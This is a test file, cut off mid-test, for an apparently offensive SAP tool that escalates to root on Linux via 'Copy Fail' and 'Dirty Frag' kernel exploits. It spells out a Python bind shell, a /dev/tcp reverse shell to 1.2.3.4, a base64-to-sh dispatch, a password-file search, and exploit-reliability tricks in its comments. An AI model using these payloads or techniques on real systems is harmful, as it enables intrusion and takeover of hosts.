#!/usr/bin/env python3
"""Tests for the Linux LPE auto-picker + Dirty Frag prereq probe.

All offline; SAPXPG and the dirtyfrag binary delivery are mocked.
"""
from __future__ import annotations

import os
from unittest.mock import patch

import pytest


# ===========================================================================
# Helpers
# ===========================================================================

@pytest.fixture(autouse=True)
def _no_sleep(monkeypatch):
    """copyfail and dirtyfrag's race-retry loops insert
    `time.sleep(0.5)` between failed attempts.  In production
    each retry costs ~0.5s of kernel-settling time; in tests
    this would add ~2s per failing-exploit test (4 sleeps × 5
    attempts in the failure path).  Patch it out globally so
    tests stay fast.

    Production retries on the box are NOT affected - they still
    sleep as designed; only the unit test environment skips."""
    monkeypatch.setattr("time.sleep", lambda *a, **kw: None)


def _node(os_type="Linux"):
    from sapmap_models import SAPNode
    return SAPNode(sid="LIN", ip="10.0.0.1", hostname="linhost",
                   system_type="ABAP", os_type=os_type)


def _exec_gw_canned(map_in_out):
    """Build a fake execute_gw_command that pattern-matches (prog, params)
    pairs from ``map_in_out`` (dict {(prog, params): output_lines}).
    Unknown calls return empty output."""
    def _fake(node, prog, params, long_params=""):
        for (p, a), out in map_in_out.items():
            if prog == p and (a is None or params == a):
                return {"output": out, "success": True}
        return {"output": [], "success": True}
    return _fake


# ===========================================================================
# Dirty Frag prereq probe
# ===========================================================================

def test_dirtyfrag_windows_short_circuits():
    """Windows hosts must early-exit with reason set, no SAPXPG calls."""
    from sapmap_dirtyfrag import check_dirtyfrag
    with patch("sapmap_exploit.execute_gw_command") as gw:
        out = check_dirtyfrag(_node(os_type="Windows Server 2019"))
    assert out["vulnerable"] is False
    assert "Windows" in out["reason"]
    gw.assert_not_called()


def test_dirtyfrag_non_x86_arch_fails():
    """ARM64 / aarch64 hosts must report the unsupported-arch reason."""
    from sapmap_dirtyfrag import check_dirtyfrag
    fake = _exec_gw_canned({
        ("uname", "-r"): ["6.12.0-generic"],
        ("uname", "-m"): ["aarch64"],
    })
    with patch("sapmap_exploit.execute_gw_command", side_effect=fake):
        out = check_dirtyfrag(_node())
    assert out["vulnerable"] is False
    assert "x86_64" in out["reason"]


def test_dirtyfrag_modprobe_blacklist_short_circuits():
    """If /etc/modprobe.d/dirtyfrag.conf has the upstream-recommended
    blacklist, neither variant will load — must report mitigation."""
    from sapmap_dirtyfrag import check_dirtyfrag
    fake = _exec_gw_canned({
        ("uname", "-r"): ["6.17.0-23-generic"],
        ("uname", "-m"): ["x86_64"],
        ("cat",   "/etc/modprobe.d/dirtyfrag.conf"): [
            "install esp4 /bin/false",
            "install esp6 /bin/false",
            "install rxrpc /bin/false",
        ],
    })
    with patch("sapmap_exploit.execute_gw_command", side_effect=fake):
        out = check_dirtyfrag(_node())
    assert out["vulnerable"] is False
    assert out["mitigation_applied"] is True
    assert "blacklist" in out["reason"].lower()


def test_dirtyfrag_neither_path_viable_when_unshare_blocked_no_rxrpc():
    """If unshare(-U) fails (AppArmor) AND rxrpc.ko is unavailable,
    the host is effectively immune."""
    from sapmap_dirtyfrag import check_dirtyfrag
    fake = _exec_gw_canned({
        ("uname", "-r"): ["6.12.0-generic"],
        ("uname", "-m"): ["x86_64"],
        ("cat",   "/etc/modprobe.d/dirtyfrag.conf"): [],
        ("unshare", None): ["unshare: namespace creation failed"],
        ("lsmod",   ""): ["Module Size Used by"],
        ("modinfo", "rxrpc"): ["modinfo: ERROR: Module rxrpc not found"],
    })
    with patch("sapmap_exploit.execute_gw_command", side_effect=fake):
        out = check_dirtyfrag(_node())
    assert out["vulnerable"] is False
    assert out["esp_path_ok"] is False
    assert out["rxrpc_path_ok"] is False


def test_dirtyfrag_blob_missing_makes_vulnerable_false():
    """Even with viable kernel + path, if the vendored binary blob isn't
    built yet, we must report not-vulnerable + tell the operator how to
    build it."""
    from sapmap_dirtyfrag import check_dirtyfrag
    fake = _exec_gw_canned({
        ("uname", "-r"): ["6.17.0-23-generic"],
        ("uname", "-m"): ["x86_64"],
        ("cat",   "/etc/modprobe.d/dirtyfrag.conf"): [],
        ("unshare", None): ["DF_NS_OK_12345"],
        ("lsmod",   ""): ["rxrpc 81920 0"],
        ("modinfo", "rxrpc"): ["filename: /lib/modules/.../rxrpc.ko"],
    })
    # Force "blob missing" regardless of repo state
    with patch("sapmap_exploit.execute_gw_command", side_effect=fake), \
         patch("sapmap_dirtyfrag._load_blob", return_value=None):
        out = check_dirtyfrag(_node())
    assert out["vulnerable"] is False
    assert out["blob_available"] is False
    assert "build.sh" in out["reason"]


def test_dirtyfrag_full_viability_with_blob():
    """When kernel + esp/rxrpc + blob are all present, vulnerable=True."""
    from sapmap_dirtyfrag import check_dirtyfrag
    fake = _exec_gw_canned({
        ("uname", "-r"): ["6.17.0-23-generic"],
        ("uname", "-m"): ["x86_64"],
        ("cat",   "/etc/modprobe.d/dirtyfrag.conf"): [],
        ("unshare", None): ["DF_NS_OK_99"],
        ("lsmod",   ""): ["rxrpc 81920 0"],
        ("modinfo", "rxrpc"): ["filename: /lib/modules/.../rxrpc.ko"],
    })
    with patch("sapmap_exploit.execute_gw_command", side_effect=fake), \
         patch("sapmap_dirtyfrag._load_blob",
               return_value={"hex": "00", "size": 1, "sha256": "abc"}):
        out = check_dirtyfrag(_node())
    assert out["vulnerable"] is True
    assert out["esp_path_ok"] is True
    assert out["rxrpc_path_ok"] is True


# ===========================================================================
# Auto-picker priority
# ===========================================================================

def test_auto_picker_prefers_copyfail_when_both_viable():
    """Copy Fail wins precedence — pure-Python, smaller blast radius."""
    from sapmap_lpe_auto import check_linux_lpe
    cf_res = {"vulnerable": True, "kernel": "6.4.0", "reason": "ok"}
    df_res = {"vulnerable": True, "kernel": "6.4.0", "arch": "x86_64",
              "reason": "ok", "mitigation_applied": False}
    with patch("sapmap_copyfail.check_copyfail", return_value=cf_res), \
         patch("sapmap_dirtyfrag.check_dirtyfrag", return_value=df_res):
        out = check_linux_lpe(_node())
    assert out["method"] == "copyfail"


def test_auto_picker_falls_back_to_dirtyfrag_when_copyfail_patched():
    """Patched-against-Copy-Fail kernel => Dirty Frag picks up the slack."""
    from sapmap_lpe_auto import check_linux_lpe
    cf_res = {"vulnerable": False, "kernel": "6.18.22", "reason": "patched"}
    df_res = {"vulnerable": True, "kernel": "6.18.22", "arch": "x86_64",
              "reason": "ok", "mitigation_applied": False}
    with patch("sapmap_copyfail.check_copyfail", return_value=cf_res), \
         patch("sapmap_dirtyfrag.check_dirtyfrag", return_value=df_res):
        out = check_linux_lpe(_node())
    assert out["method"] == "dirtyfrag"


def test_auto_picker_returns_none_when_neither_viable():
    """Both unavailable => no method, no run_linux_lpe attempt."""
    from sapmap_lpe_auto import check_linux_lpe
    cf_res = {"vulnerable": False, "kernel": "6.18.22", "reason": "patched"}
    df_res = {"vulnerable": False, "kernel": "6.18.22", "arch": "x86_64",
              "reason": "no rxrpc, no userns",
              "mitigation_applied": False}
    with patch("sapmap_copyfail.check_copyfail", return_value=cf_res), \
         patch("sapmap_dirtyfrag.check_dirtyfrag", return_value=df_res):
        out = check_linux_lpe(_node())
    assert out["method"] is None
    assert "Copy Fail" in out["summary"]
    assert "Dirty Frag" in out["summary"]


def test_force_env_overrides_auto():
    """SAPMAP_LPE_FORCE=dirtyfrag forces Dirty Frag even when Copy Fail
    is viable (operator override)."""
    from sapmap_lpe_auto import check_linux_lpe
    cf_res = {"vulnerable": True, "kernel": "6.4.0", "reason": "ok"}
    df_res = {"vulnerable": True, "kernel": "6.4.0", "arch": "x86_64",
              "reason": "ok", "mitigation_applied": False}
    with patch("sapmap_copyfail.check_copyfail", return_value=cf_res), \
         patch("sapmap_dirtyfrag.check_dirtyfrag", return_value=df_res), \
         patch.dict(os.environ, {"SAPMAP_LPE_FORCE": "dirtyfrag"}):
        out = check_linux_lpe(_node())
    assert out["method"] == "dirtyfrag"


def test_run_linux_lpe_dispatches_to_picked_method():
    """run_linux_lpe must call the picked method's run_as_root and tag
    the corresponding *_root_obtained on the node."""
    from sapmap_lpe_auto import run_linux_lpe
    cf_res = {"vulnerable": False, "kernel": "6.18.22", "reason": "patched"}
    df_res = {"vulnerable": True, "kernel": "6.18.22", "arch": "x86_64",
              "reason": "ok", "mitigation_applied": False}
    n = _node()
    with patch("sapmap_copyfail.check_copyfail", return_value=cf_res), \
         patch("sapmap_dirtyfrag.check_dirtyfrag", return_value=df_res), \
         patch("sapmap_dirtyfrag.run_as_root",
               return_value={"ok": True, "stdout": "uid=0", "error": ""}) \
             as df_run, \
         patch("sapmap_copyfail.run_as_root",
               return_value={"ok": False, "stdout": "", "error": "x"}) \
             as cf_run:
        out = run_linux_lpe(n, "id")
    assert out["ok"] is True
    assert out["method"] == "dirtyfrag"
    df_run.assert_called_once()
    cf_run.assert_not_called()
    assert n.dirtyfrag_root_obtained is True
    assert n.copyfail_root_obtained is False


def test_run_linux_lpe_no_method_returns_clean_error():
    """Both methods unviable -> error response, no run_as_root call."""
    from sapmap_lpe_auto import run_linux_lpe
    cf_res = {"vulnerable": False, "kernel": "?", "reason": "x"}
    df_res = {"vulnerable": False, "kernel": "?", "arch": "x86_64",
              "reason": "y", "mitigation_applied": False}
    n = _node()
    with patch("sapmap_copyfail.check_copyfail", return_value=cf_res), \
         patch("sapmap_dirtyfrag.check_dirtyfrag", return_value=df_res), \
         patch("sapmap_dirtyfrag.run_as_root") as df_run, \
         patch("sapmap_copyfail.run_as_root") as cf_run:
        out = run_linux_lpe(n, "id")
    assert out["ok"] is False
    assert out["method"] == ""
    df_run.assert_not_called()
    cf_run.assert_not_called()


# ===========================================================================
# Explicit operator method-choice (bypasses cache and auto-pick)
# ===========================================================================


def test_explicit_copyfail_bypasses_dirtyfrag_cache():
    """Operator picks Copy Fail explicitly even though Dirty Frag had
    previously won root and was the cached method — bug repro for the
    'sticky Dirty Frag' regression where the picker kept reusing the
    slow path on hosts where Copy Fail was viable."""
    from sapmap_lpe_auto import run_linux_lpe
    n = _node()
    n.linux_lpe_method = "dirtyfrag"
    n.dirtyfrag_root_obtained = True
    with patch("sapmap_copyfail.run_as_root",
               return_value={"ok": True, "stdout": "uid=0",
                              "error": ""}) as cf_run, \
         patch("sapmap_dirtyfrag.run_as_root",
               return_value={"ok": True, "stdout": "should-not-run",
                              "error": ""}) as df_run:
        out = run_linux_lpe(n, "id", method="copyfail")
    assert out["ok"] is True
    assert out["method"] == "copyfail"
    cf_run.assert_called_once()
    df_run.assert_not_called()


def test_explicit_dirtyfrag_chosen_runs_dirtyfrag():
    """Operator can still force Dirty Frag when they want it."""
    from sapmap_lpe_auto import run_linux_lpe
    n = _node()
    with patch("sapmap_copyfail.run_as_root",
               return_value={"ok": True, "stdout": "should-not-run",
                              "error": ""}) as cf_run, \
         patch("sapmap_dirtyfrag.run_as_root",
               return_value={"ok": True, "stdout": "uid=0",
                              "error": ""}) as df_run:
        out = run_linux_lpe(n, "id", method="dirtyfrag")
    assert out["ok"] is True
    assert out["method"] == "dirtyfrag"
    df_run.assert_called_once()
    cf_run.assert_not_called()


def test_explicit_method_ignores_env_force():
    """When the operator passes method= explicitly, SAPMAP_LPE_FORCE is
    ignored — explicit GUI choice trumps environment-level overrides."""
    from sapmap_lpe_auto import run_linux_lpe
    n = _node()
    with patch("sapmap_copyfail.run_as_root",
               return_value={"ok": True, "stdout": "uid=0",
                              "error": ""}) as cf_run, \
         patch("sapmap_dirtyfrag.run_as_root") as df_run, \
         patch.dict(os.environ, {"SAPMAP_LPE_FORCE": "dirtyfrag"}):
        out = run_linux_lpe(n, "id", method="copyfail")
    assert out["method"] == "copyfail"
    cf_run.assert_called_once()
    df_run.assert_not_called()


def test_no_method_passed_uses_autopicker_preferring_copyfail():
    """Backwards-compat: method=None falls back to auto-pick which
    prefers Copy Fail when both are viable."""
    from sapmap_lpe_auto import run_linux_lpe
    cf_res = {"vulnerable": True, "kernel": "6.4.0", "reason": "ok"}
    df_res = {"vulnerable": True, "kernel": "6.4.0", "arch": "x86_64",
              "reason": "ok", "mitigation_applied": False}
    n = _node()
    with patch("sapmap_copyfail.check_copyfail", return_value=cf_res), \
         patch("sapmap_dirtyfrag.check_dirtyfrag", return_value=df_res), \
         patch("sapmap_copyfail.run_as_root",
               return_value={"ok": True, "stdout": "uid=0",
                              "error": ""}) as cf_run, \
         patch("sapmap_dirtyfrag.run_as_root") as df_run:
        out = run_linux_lpe(n, "id")
    assert out["method"] == "copyfail"
    cf_run.assert_called_once()
    df_run.assert_not_called()


# ===========================================================================
# Copy Fail exploit-script generator — Python template safety
# ===========================================================================
# The exploit dropped to /tmp/.cf_s.py runs as the foothold user.  It
# embeds the operator command inside a `_wf.write(<literal>)` call so
# the root wrapper script writes the command before exec'ing su.
# Previously the substitution used a sh-style escape (`'` -> `'\''`)
# which IS correct for SHELL contexts but INVALID inside a Python
# single-quoted string literal — operator-reported regression on S4H
# where the bind-shell python socket-trick payload (six embedded `'`
# chars from `__import__('socket')` etc.) crashed the script with
# SyntaxError at the _wf.write line and the wrapper was never
# written.  Fix uses Python's repr() so ANY embedded character is
# safely encoded.


def _build_cf_exploit_script(command: str) -> str:
    """Re-run the substitution logic from sapmap_copyfail.run_as_root
    (the parts that build the exploit script text) so we can assert
    Python validity offline without firing SAPXPG / ELF builders."""
    import sapmap_copyfail as _cf
    # Fake a tiny ELF so _build_elf doesn't blow up on a missing
    # wrapper path.  We don't actually execute the script, just
    # parse it.
    elf_hex = "90" * 16   # nop sled, valid hex
    full_shell_cmd = command + ' > /tmp/.cf_result 2>&1\n'
    safe_cmd_pyliteral = repr(full_shell_cmd)
    script = _cf._EXPLOIT_TEMPLATE.replace('__ELF_HEX__', elf_hex)
    script = script.replace('__COMMAND_PY_LITERAL__', safe_cmd_pyliteral)
    return script


def test_cf_exploit_script_is_valid_python_with_no_quotes():
    """Baseline — `id` has no special chars.  Just make sure the
    new template doesn't regress the simple case."""
    import ast
    script = _build_cf_exploit_script("id")
    ast.parse(script)   # raises SyntaxError if invalid


def test_cf_exploit_script_is_valid_python_with_single_quotes():
    """Regression for the S4H bug.  The bind-shell payload
    `python3 -c o=__import__('os');...s=__import__('socket')` has
    multiple embedded single quotes.  Previously this generated a
    SyntaxError-laden script.  Must now parse cleanly."""
    import ast
    payload = (
        "(nohup python3 -c "
        "o=__import__('os');o.fork()and(o._exit(0));"
        "o.close(1);o.close(2);"
        "s=__import__('socket').socket(2,1);"
        "s.setsockopt(1,2,1);s.bind(('',4444));s.listen(1);"
        "c,a=s.accept();"
        "[o.dup2(c.fileno(),i)for(i)in(0,1,2)];"
        "o.execv('/bin/bash',['/bin/bash','-i']) "
        "</dev/null >/dev/null 2>&1 &)"
    )
    script = _build_cf_exploit_script(payload)
    # Must parse without SyntaxError
    ast.parse(script)
    # Cross-check: the script literally contains the original payload
    # (so the substitution didn't quietly drop / mutate anything).
    assert payload in script or repr(payload + ' > /tmp/.cf_result 2>&1\n')[1:-1] in script


def test_cf_exploit_script_is_valid_python_with_backslashes_and_double_quotes():
    """Belt-and-braces: repr() must also handle the OS Terminal case
    where the operator types arbitrary shell with mixed quoting,
    e.g. `find / -name "*.cfg" -exec grep -l 'password' {} \\;` ."""
    import ast
    payload = (
        r"""find / -name "*.cfg" -exec grep -l 'password' {} \;"""
    )
    script = _build_cf_exploit_script(payload)
    ast.parse(script)


def test_linuxlpe_shell_dispatch_base64_encodes_payload():
    """Operator clicks Start on the Reverse Shell modal with
    method=linuxlpe_root.  The handler must build a full_cmd of
    shape ``echo <b64> | base64 -d | sh`` so the operator command
    going to copyfail/dirtyfrag has only safe chars (base64 alphabet
    + pipes).  Locks the shape against a regression where someone
    pastes the raw python -c command back into copyfail's broken
    sh-style escape path."""
    import sapmap_gui

    # Use the actual bind-payload params_str shape (the S4H
    # regression payload).
    py_code = (
        "o=__import__('os');o.fork()and(o._exit(0));"
        "o.close(1);o.close(2);"
        "s=__import__('socket').socket(2,1);"
        "s.setsockopt(1,2,1);s.bind(('',4444));s.listen(1);"
        "c,a=s.accept();"
        "[o.dup2(c.fileno(),i)for(i)in(0,1,2)];"
        "o.execv('/bin/bash',['/bin/bash','-i'])"
    )
    out = sapmap_gui._build_linuxlpe_shell_dispatch(
        "python3", f"-c {py_code}")

    # Shape: echo <b64> | base64 -d | sh
    assert out.startswith("echo "), out
    assert " | base64 -d | sh" in out, out

    # No raw single quotes in the dispatch (those would break
    # copyfail's Python template even with the repr() fix - belt
    # and braces; we want the dispatch to be invariant to template
    # changes downstream).
    assert "'" not in out, (
        f"Dispatch must not contain raw single quotes "
        f"(would break Python template); got: {out[:200]!r}")
    # No parentheses either — only safe chars on the way to sh.
    assert "(" not in out and ")" not in out, (
        f"Dispatch must not contain raw parens; got: {out[:200]!r}")


def test_linuxlpe_shell_dispatch_inner_payload_decodes_to_shquoted_python_c():
    """The base64 between `echo` and `| base64 -d | sh` must decode
    to a properly sh-quoted invocation where /bin/sh, after parsing,
    delivers the EXACT py_code as the single -c argument to python3.

    This is the core of the S4H regression fix: the previous code
    interpolated py_code directly into a sh wrapper, so sh's
    metacharacter interpretation of `(...)` and `'...'` inside
    `__import__('socket')` broke the python -c argument into
    fragments.  shlex.quote ensures sh sees py_code as ONE arg."""
    import sapmap_gui
    import base64
    import shlex

    py_code = "s=__import__('socket').socket(2,1);s.connect(('1.2.3.4',4444))"
    out = sapmap_gui._build_linuxlpe_shell_dispatch("python3", f"-c {py_code}")

    # Extract the base64 blob between `echo ` and ` |`
    b64 = out[len("echo "):out.index(" |")]
    inner = base64.b64decode(b64).decode()

    # Must be wrapped in a subshell `(...)` so the trailing & doesn't
    # combine with the outer wrapper's redirect.
    assert inner.startswith("(") and inner.endswith(")"), inner
    # Must use nohup so the python child survives the wrapper exit.
    assert "nohup python3 -c " in inner, inner
    # Stdio detached + backgrounded.
    assert "</dev/null >/dev/null 2>&1 &" in inner, inner

    # The critical assertion: when /bin/sh parses the inner payload,
    # python3 receives py_code as a single -c argument verbatim
    # (no fragmentation, no shell mutation).  shlex.split mirrors
    # /bin/sh's tokenisation, so we can verify offline.
    body = inner[1:-1]   # strip outer (...)
    tokens = shlex.split(body)
    # Expected: ['nohup', 'python3', '-c', '<py_code>', '</dev/null',
    #            '>/dev/null', '2>&1', '&']
    # But shlex doesn't fully handle redirects + `&`, so just look
    # for the python3 -c <py_code> trio.
    assert "nohup" in tokens
    assert "python3" in tokens
    minus_c_idx = tokens.index("-c")
    parsed_py_code = tokens[minus_c_idx + 1]
    assert parsed_py_code == py_code, (
        f"sh-parsed py_code differs from original:\n"
        f"  expected: {py_code!r}\n"
        f"  got:      {parsed_py_code!r}")


def test_linuxlpe_shell_dispatch_falls_through_when_no_dash_c():
    """If the payload doesn't start with `-c ` (future variant),
    the helper must still produce a valid `echo <b64> | base64 -d
    | sh` dispatch without crashing on the unexpected shape."""
    import sapmap_gui
    out = sapmap_gui._build_linuxlpe_shell_dispatch(
        "bash", "-i >/dev/tcp/1.2.3.4/4444 0>&1")
    assert out.startswith("echo "), out
    assert " | base64 -d | sh" in out, out


def test_linuxlpe_root_dispatch_reads_long_params_fallback_for_bind_shell():
    """S4H regression (2026-12-23): the linuxlpe_root dispatch handler
    must read the python -c argument from BOTH ``params`` and
    ``long_params`` — SXPG's PARAMS field is capped at 255 bytes, and
    the bind-shell py_code (~290 chars) ALWAYS rides long_params with
    params="".  Pre-fix, the handler only read ``params``, so
    ``_build_linuxlpe_shell_dispatch`` got an empty params_str, fell
    into the generic `else` branch, and emitted
    ``nohup python3  </dev/null >/dev/null 2>&1 &`` — a bare
    interpreter with NO -c argument.  The python process forked,
    printed nothing, and the operator's listener hung on
    ``[Errno 61] Connection refused`` forever.

    Reverse-shell was ~221 chars, fit in params, and masked the bug.
    Lock the extraction chain so both payload shapes survive."""
    import sapmap_gui
    import base64
    import shlex

    # The generator is the ground truth for what the GUI's dispatch
    # handler receives.
    payload = sapmap_gui._generate_bind_payload("linux", 4444, "python3")

    # Pin the shape _generate_bind_payload actually produces for bind
    # shells: params MUST be empty (code overflows 255), long_params
    # MUST carry the -c <code> arg.  If a future refactor makes the
    # code fit in params, the dispatch must still work — but we want
    # this test to fail LOUDLY so the pin is re-examined.
    assert payload.get("params", "") == "", (
        f"bind-shell payload unexpectedly fit in params "
        f"(shape changed?); got params={payload['params']!r}")
    assert payload.get("long_params", "").startswith("-c "), (
        f"bind-shell payload must ride long_params with `-c ` prefix; "
        f"got long_params={payload.get('long_params', '')!r}")

    # Mirror the extraction chain the GUI handler uses (the fix).
    params_str = (payload.get("params", "")
                  or payload.get("long_params", ""))
    assert params_str.startswith("-c "), (
        "LPE-root handler must fall back to long_params when params "
        "is empty — else `_build_linuxlpe_shell_dispatch` loses the "
        "actual payload")

    # End-to-end: the dispatched sh command must decode to a `python3
    # -c <py_code>` where py_code contains the bind-shell socket code.
    out = sapmap_gui._build_linuxlpe_shell_dispatch(
        payload["command"], params_str)
    b64 = out[len("echo "):out.index(" |")]
    inner = base64.b64decode(b64).decode()

    assert "nohup python3 -c " in inner, (
        f"inner payload lost -c argument — this is the S4H "
        f"regression; got: {inner!r}")

    # Verify the sh-parsed -c argument is the FULL bind-shell code,
    # not a truncated/mutated fragment.
    body = inner[1:-1]   # strip outer (...)
    tokens = shlex.split(body)
    assert "python3" in tokens and "-c" in tokens, tokens
    py_code = tokens[tokens.index("-c") + 1]
    # The bind-shell code characteristic markers (socket bind, listen,
    # accept, execv('/bin/bash')).
    assert "s.bind((" in py_code, py_code
    assert "s.listen(" in py_code, py_code
    assert "s.accept()" in py_code, py_code
    assert "/bin/bash" in py_code, py_code


def test_copyfail_uses_unique_result_path_per_run():
    """Regression for the S4H stale-result bug.  /tmp has the
    sticky bit on Linux: only the file owner or root can delete
    a file there.  A SUCCESSFUL Copy Fail run leaves /tmp/.cf_result
    owned by ROOT (the patched-su wrapper ran as root + the `>`
    redirect created the file).  A subsequent run's pre-cleanup
    `rm -f /tmp/.cf_result` (as the SAP foothold user) is silently
    blocked by the sticky bit, the old root-owned file persists,
    and when the new run's exploit lost the race, the stale uid=0
    content got misread as the new run's success.

    Fix: each run uses a UNIQUE RESULT path
    (/tmp/.cf_result_<8hex>), so no previous run's leftover can
    interfere.  Lock the shape so a future refactor doesn't
    accidentally revert to the shared path."""
    from sapmap_copyfail import run_as_root

    n = _node()
    n.gw_vulnerable = True
    n.copyfail_kernel = "6.18.21"

    gw_calls = []
    def _fake_egc(node, prog, params="", long_params=""):
        gw_calls.append((prog, params, long_params[:200] if long_params else ""))
        # Simulate exploit failure: result file never written.
        if prog in ("base64", "sudo") and ".cf_result" in params:
            return {"output": ["No such file or directory"], "success": False}
        return {"output": [], "success": True}

    with patch("sapmap_exploit.execute_gw_command", side_effect=_fake_egc):
        out1 = run_as_root(n, "id")
        out2 = run_as_root(n, "whoami")

    # Extract the result paths used in each run from the long_params
    # of the python3 -c calls that build the exploit script (those
    # contain the RESULT path that the wrapper redirects to).
    result_paths = set()
    for (prog, params, lp) in gw_calls:
        # Look for ".cf_result_" mentions anywhere - rm cleanup,
        # base64 reads, etc.
        for haystack in (params, lp):
            import re as _re
            for m in _re.finditer(r"/tmp/\.cf_result_[0-9a-f]+", haystack):
                result_paths.add(m.group())

    assert len(result_paths) >= 2, (
        f"Each run must use a UNIQUE /tmp/.cf_result_<id> path; "
        f"found only {result_paths!r} across 2 runs - paths are "
        f"being shared.  Stale-read trap can resurface.")
    # And NONE of them should be the shared /tmp/.cf_result path
    # (the trap path).
    bare = {p for p in result_paths if p == "/tmp/.cf_result"}
    assert not bare, (
        f"Found shared /tmp/.cf_result path in use - regression "
        f"of the S4H bug; got: {result_paths!r}")


def test_copyfail_exploit_script_warms_su_page_cache_before_patches():
    """The exploit script must read /usr/bin/su into the page cache
    IN-PROCESS before the _write4 patch loop, to counteract the
    upload-induced eviction.

    Operator-reported S4D regression: bind-shell payload (3103-byte
    script, 104 chunks) lost the race 5/5 times even though the
    smaller `id` test (2068-byte script, 69 chunks) won on attempt
    1.  The extra chunks churn the kernel cache enough to evict
    /usr/bin/su's pages by the time we fire the exploit.  Reading
    the file back into cache IMMEDIATELY before the patch loop
    minimises the eviction window between read + patch + execve."""
    import sapmap_copyfail
    # Inspect the actual template content - the warm-up must be in
    # the source so it ends up in every generated script.
    tmpl = sapmap_copyfail._EXPLOIT_TEMPLATE
    assert "open('/usr/bin/su', 'rb')" in tmpl, (
        f"Exploit template must open /usr/bin/su for read "
        f"before patching; not found in template")
    # Belt and braces: assert the warm-up appears BEFORE the
    # _write4 patch loop in the script (order matters - the read
    # must finish before patches start).
    warmup_idx = tmpl.index("open('/usr/bin/su', 'rb')")
    write4_loop_idx = tmpl.index("_write4(_i, _elf[_i:_i + 4])")
    assert warmup_idx < write4_loop_idx, (
        "warm-up read of /usr/bin/su must come BEFORE the "
        "_write4 patch loop in the exploit template")


def test_copyfail_exploit_script_hammers_su_first_page_before_fork():
    """In addition to the full-file warm-up read at the start of
    the script, the template runs a tight loop right before
    os.fork() that re-reads /usr/bin/su's first 4KB N times.

    Rationale: even after the warm-up, the kernel's LRU /
    kswapd can evict the patched page between the _write4 loop
    and execve.  Re-reading the page bumps its LRU position
    multiple times in quick succession, making eviction in the
    critical patch→fork→execve window much less likely.

    Operator-reported S4D regression: bind-shell deployment lost
    5/5 attempts with EMPTY stdout (= execve in the patched-su
    shellcode silently failed because the patched page was
    evicted by the time execve loaded /usr/bin/su).  Hammer-loop
    fixes this; warm-up alone wasn't enough."""
    import sapmap_copyfail
    tmpl = sapmap_copyfail._EXPLOIT_TEMPLATE
    # Hammer-loop appears AFTER the _write4 patch loop and
    # BEFORE the os.fork() call.  Look for a re-read of
    # /usr/bin/su between those landmarks.
    write4_idx = tmpl.index("_write4(_i, _elf[_i:_i + 4])")
    fork_idx = tmpl.index("_pid = os.fork()")
    hammer_section = tmpl[write4_idx:fork_idx]
    assert hammer_section.count("open('/usr/bin/su', 'rb')") >= 1, (
        f"Expected at least one re-read of /usr/bin/su between "
        f"the _write4 patch loop and os.fork() to keep the "
        f"patched page hot; got: {hammer_section!r}")
    # And the re-read must be inside a for loop (hammering, not
    # a single read).
    assert "for " in hammer_section, (
        f"Hammer section should be a loop (multiple reads); "
        f"got: {hammer_section!r}")


def test_copyfail_warmup_uses_try_except_to_swallow_read_errors():
    """The warm-up read is wrapped in try/except so a rare
    read-permission failure (e.g. /usr/bin/su unreadable on a
    weirdly-hardened image) doesn't crash the entire exploit
    before the _write4 loop even gets a chance to run.  Patch
    failures should surface from the actual exploit pathway, not
    from the warm-up.

    The template is intentionally MINIMAL (no comment blocks
    inside the string - they bloat the shipped script and worsen
    the upload-induced page-cache churn).  Look for the try/except
    construct directly around the warm-up open() call rather than
    relying on comment markers."""
    import sapmap_copyfail
    tmpl = sapmap_copyfail._EXPLOIT_TEMPLATE
    # Find the warm-up open() call and verify it's inside a try
    # block.  Walk back from the open() to the nearest preceding
    # statement keyword - that should be `try:`.
    warm_idx = tmpl.index("open('/usr/bin/su', 'rb')")
    # The warm-up has the shape:
    #   try:
    #       with open('/usr/bin/su', 'rb') as _wsu: _wsu.read()
    #   except Exception: pass
    # so `try:` must appear within ~50 chars before the open(),
    # and `except` within ~100 chars after.
    pre = tmpl[max(0, warm_idx - 50):warm_idx]
    post = tmpl[warm_idx:warm_idx + 200]
    assert "try:" in pre, (
        f"No `try:` before warm-up read; pre-context: {pre!r}")
    assert "except" in post, (
        f"No `except` after warm-up read; post-context: {post!r}")


def test_dirtyfrag_warms_su_page_cache_before_each_attempt():
    """Dirty Frag mirror: read /usr/bin/su via SAPXPG `cat` right
    before each binary attempt.  Less surgical than copyfail's
    in-process warm-up (the SAPXPG round-trip leaves a ~200ms
    eviction window) but better than no warm-up — especially for
    the first attempt right after the upload churn."""
    from sapmap_dirtyfrag import run_as_root

    n = _node()
    n.gw_vulnerable = True
    n.dirtyfrag_kernel = "6.18.21"

    gw_calls = []
    def _fake_egc(node, prog, params="", long_params=""):
        gw_calls.append((prog, params))
        if prog in ("base64", "sudo") and ".df_result" in params:
            return {"output": ["No such file"], "success": False}
        return {"output": [], "success": True}

    with patch("sapmap_dirtyfrag._load_blob", return_value={
            "hex": "00" * 100, "size": 100, "sha256": "a" * 64}), \
         patch("sapmap_exploit.execute_gw_command", side_effect=_fake_egc):
        out = run_as_root(n, "id")

    # Find each `cat /usr/bin/su` warm-up call and the `/tmp/.df_bin`
    # binary execution call - the cat must IMMEDIATELY precede the
    # binary, with no other SAPXPG calls between them, on every
    # retry attempt.
    cat_idxs = [i for i, (p, a) in enumerate(gw_calls)
                  if p == "cat" and "/usr/bin/su" in a]
    bin_idxs = [i for i, (p, a) in enumerate(gw_calls)
                  if p == "/tmp/.df_bin"]
    assert len(cat_idxs) >= 1, (
        "Must call `cat /usr/bin/su` at least once to warm the "
        "page cache before firing the binary")
    assert len(bin_idxs) >= 1, "Binary must be invoked"
    # Every binary invocation must be preceded by a cat warm-up.
    for bin_i in bin_idxs:
        # The cat call must be the IMMEDIATELY previous call
        # (no other SAPXPG round-trip allowed to evict between
        # them).
        prev_call = gw_calls[bin_i - 1] if bin_i > 0 else None
        assert prev_call is not None
        assert prev_call[0] == "cat" and "/usr/bin/su" in prev_call[1], (
            f"Binary call at idx {bin_i} not immediately preceded "
            f"by `cat /usr/bin/su` warm-up; prev call was: "
            f"{prev_call!r}")


def test_copyfail_progress_cb_fires_during_upload_and_attempts():
    """copyfail.run_as_root accepts a ``progress_cb`` callback that
    fires during major steps so the GUI's bind-shell status row can
    update during the ~30-90s chunked upload + exploit attempts.

    Operator-reported S4D issue: the bind-shell modal showed a
    single static "Routing payload through Linux LPE..." line for
    2 minutes while 104 chunks uploaded — looked frozen."""
    from sapmap_copyfail import run_as_root

    n = _node()
    n.gw_vulnerable = True
    n.copyfail_kernel = "6.18.21"

    progress_msgs = []
